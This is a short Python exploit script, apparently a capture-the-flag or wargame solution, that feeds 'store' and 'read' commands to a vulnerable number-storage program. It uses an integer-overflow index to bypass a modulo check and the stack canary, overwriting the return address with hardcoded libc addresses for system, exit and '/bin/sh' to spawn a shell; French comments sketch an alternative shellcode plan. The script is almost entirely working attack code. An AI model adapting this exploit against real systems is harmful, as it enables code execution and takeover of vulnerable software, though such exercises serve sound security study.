import sys
import time

system_addr   = "4159090384"  # 0xf7e6aed0
exit_addr     = "4158949232"  # 0xf7e5eb70
binSh_addr    = "4160264172"  # 0xf7f897ec
buf_addr      = "4294958200"  # 0xffffdc78

def writeNSleep(s):
    sys.stdout.write(s)
    sys.stdout.write("\n")
    sys.stdout.flush()
    time.sleep(0.1)

writeNSleep("store")
writeNSleep(system_addr)
#114 + (0x100000000 / 4) = 114 + 1073741824 = 1073741938
#1073741938 % 3 = 2
writeNSleep("1073741938") #Some math, substract addresses then /4.

writeNSleep("store")
writeNSleep(exit_addr)
writeNSleep("115")

writeNSleep("store")
writeNSleep(binSh_addr)
writeNSleep("116")

for i in range(110, 120):
    writeNSleep("read")
    writeNSleep(str(i))



sys.stdout.write("quit\n")
# sys.stdout.flush()

#Donc l'idee, c'est que dans la commande Store, on va lui passer la totale du shellcode.

#en deux fois, une fois on va re ecrire dans le buffer, en mettant un nospled tout les 3 characteres pour eviter la condition

#ensuite, on directement re ecrire par dessus la valeur de retour avec store, comme ca on evite le canary.



#J'ai donc besoin de trouver 

#-> L'addresse de mon buffer (dans mes nospled idealement)

#-> L'addresse de la valeur de retour

#-> Je fais 3 essais avec mon shellcode en decallant de un a chaque fois, et normalement au bout d'un moment ca devrait se goupiller.
